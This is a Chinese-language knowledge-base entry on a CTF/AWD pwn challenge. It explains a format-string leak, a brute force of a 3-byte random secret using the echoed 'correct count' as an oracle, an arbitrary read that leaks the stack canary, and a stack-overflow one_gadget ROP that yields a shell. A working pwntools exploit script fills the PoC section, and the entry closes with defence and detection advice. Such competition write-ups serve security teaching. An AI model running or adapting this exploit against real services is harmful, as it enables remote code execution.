---
id: ctf-pwn-format-string-correct-count-oracle-brute-random-canary-rop
title: 格式化字符串泄漏 + 用回显的「猜中数量」作 oracle 至多 256×3 次爆破 3 字节随机数：%x%x%x%lx 泄 ld.so 地址，任意读泄 canary，栈溢出 one_gadget ROP（AWD 攻击 exp）
type: scenario
domain: ctf
path: ctf/pwn
technique: format-string-correct-count-oracle-brute-random-arb-read-canary-rop
tags:
- ctf
- pwn
- format-string
- oracle
- brute-force
- flag-string
- arbitrary-read
- canary
- rop
- awd
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T03:47:53+08:00'
  notes: 已对照原文 exp 核对（gou 格式串 leak、%x%x 猜中数量 oracle 爆破、gang 任意读 canary、栈溢出 ROP）；未实测
url: /docs/ctf/pwn/ctf-pwn-format-string-correct-count-oracle-brute-random-canary-rop/
draft: false
kb_aliases:
- 格式化字符串猜中数量 oracle
- 3 字节随机数 256*3 爆破
- '%x%x 回显猜中个数'
- 猜中数量 爆破
- AWD pwn exp
- 任意读 leak canary
- 格式化字符串泄 ld.so
---

## 一句话结论

函数 `gou` 把用户输入当格式串 `printf` 且有「猜 3 字节随机数」的校验：直接盲猜概率 1/256³ 不可行，但用 `身份串+猜测字节+%x%x` 提交时第二个 `%x` 泄漏的正是「已猜中的字节数」，以它为 oracle 逐字节枚举（每字节至多 256 次、跳过 `$`/`*`/`n` 等格式字符）即可在 ≤256×3 次内凑齐 3 字节；同一漏洞 `%x%x%x%lx` 还泄漏 ld.so 附近地址，接着 `gang` 函数提供任意读（按泄漏地址读出 15 字节 canary），最后栈溢出用 canary + one_gadget 构造 ROP 拿 shell（AWD 攻防中打对方服务）。

## 原理

- **格式化字符串泄漏**：`gou` 把输入交给 `printf` 风格函数；`%x%x%x%lx` 能泄漏若干栈值，其中一个是 ld.so/libc 附近的地址（原文 `tbase=libc-0x5D3700` 作为后续任意读/ROP 的基址）。
- **把「猜中数量」变成 oracle**：程序要求猜 3 字节随机 secret；提交 `已猜前缀 + 候选字节 + %x%x` 时，输出里第 2 个 `%x` 字段是「猜对了几个字节」（第 i 个正确则显示 i）。原文 `brute()`：`for i in range(3): for q in range(1,256): if chr(q) in '$*n': continue; if gou(secret+chr(q)+'%x%x')[i+3]==str(i+1): secret+=chr(q); break`——逐字节确认，总尝试 ≤ 3×256，避免 2^24 盲爆。
- **任意读泄漏 canary**：`gang` 函数（输入 1 进入）声称「Winner winner, chicken dinner. The whole memory is yours, now pick one chicken:」，让你输入一个地址并打印该处数据；传入泄漏的 `tbase+0x5D3728+1` 附近地址，读回 15 字节 canary（canary 就在该附近）。
- **栈溢出 one_gadget ROP**：同一交互随后读取栈数据：`cyclic(40) + '\x00' + cookie(canary 15 字节) + p64(base+0x4526a) + '\x00'*0x100`，在 canary 之后覆盖返回地址为 one_gadget（`libc+0x4526a`），拿 shell 后 `cat flag`。
- **坑点**：本地 ld.so 与 libc.so 与服务器版本/偏移不同，原文用爆破/试探确定服务器偏移。

## 触发条件

- 目标服务存在可控格式串的输入点，且可重复交互（不退出/可重连）以做逐字节试探。
- 程序对随机值猜测给出「猜中数量」类反馈（或可用格式串读出该计数）。
- 存在任意读/栈溢出等后续原语，且有地址泄漏可定位 canary/libc。
- AWD 场景：攻击队可直连目标服务（内网/同网段）。

## 利用步骤

1. 先发 `%x%x%x%lx` 收集泄漏，找出 ld.so/libc 附近地址，算基址（`libc-0x5D3700` 类固定偏移）。
2. 逐字节爆破 3 字节 secret：对每个位置枚举 1..255（跳过 `$`、`*`、`n`），发送 `已猜前缀+chr(q)+%x%x`，读回第 2 个 `%x` 字段等于「已中字节数」时当前位置正确。
3. 拼上 `\x00` 结束 secret，通过猜数校验。
4. 进 `gang`：选 1，输入泄漏地址（`tbase+0x5D3728+1` 等）读回 canary 15 字节。
5. 构造溢出：`cyclic(40)+'\x00'+canary+p64(one_gadget)`，拿到 shell 后 `cat flag`。

## PoC

```python
# 原文 exp 核心（简化；远程为 AWD 内网目标）
def gou(x, con=False):
    io.sendlineafter(b'> ', b'2')
    io.sendlineafter(b'airdrop. Tell me your position:\n', x)
    if not con:
        data = io.recvuntil(b' has')[:-4]; io.recvuntil(b'> ')
        return data
    io.recvuntil(b'> ')

def gang(x):
    io.sendline(b'1')
    io.sendlineafter(b'now pick one chicken:', str(x).encode())
    io.recvuntil(b'The ')
    cookie = io.recvuntil(b' ch')[:-3][:15]     # 读回 15 字节 canary
    payload = cyclic(40) + b'\x00' + cookie + p64(base + 0x4526a) + b'\x00'*0x100
    io.sendline(payload)

libc = int(gou(b'%x%x%x%lx')[5:], 16); tbase = libc - 0x5D3700
secret = b''
for i in range(3):
    for q in range(1, 256):
        c = bytes([q])
        if c in b'$*n': continue
        if gou(secret + c + b'%x%x')[i+3] == str(i+1):
            secret += c; break
gou(secret + b'\x00', True)
gang(tbase + 0x5D3728 + 1)
io.sendline(b'cat flag')
```

## 变体与关联

- 关联：[[binary-pwn-format-string-stack-position-s-leak-random-password]]（用 `%N$s` 直接读校验值绕过随机数门禁）、[[binary-pwn-format-string-canary-libc-leak-rop-system]]（格式化字符串泄 canary/libc 后栈溢出 ROP）、[[ctf-pwn-srand-time-rand-sequence-prediction]]（另一类随机数门控的预测绕过）。
- 变体：反馈可以是「猜中个数」、`strcmp` 前缀长度、响应时间等任何可区分 oracle；逐字节枚举可用二分；地址泄漏可用 `%N$p` 指定位置；canary 可用任意读或 `%s` 直接读取。
- 边界：格式串过滤字符 `$`、`*`、`n` 影响 payload 拼法；服务重启会换 canary/地址需保持同连接；libc/ld 版本偏移需与服务器匹配（不匹配可枚举）。

## 检测与防御

- 审计：找把用户输入直接当格式串的 `printf`/`syslog` 等；找会返回「猜中数量」的反馈（应避免泄露）。
- 防御：`printf("%s", buf)` 固定格式串；不向用户泄露匹配计数（统一响应）；启用 PIE/ASLR/canary/FULL RELRO；去掉不必要的任意读/危险功能；AWD 下限制外网暴露。
- 检测：短时间内大量格式串含 `%x`/`%p` 的请求（单连接几百次）或以不同前缀试探的交互模式；来自攻击队 IP 的异常 exp 流量；服务出现 one_gadget/shellcode 特征的崩溃或 shell 调用。
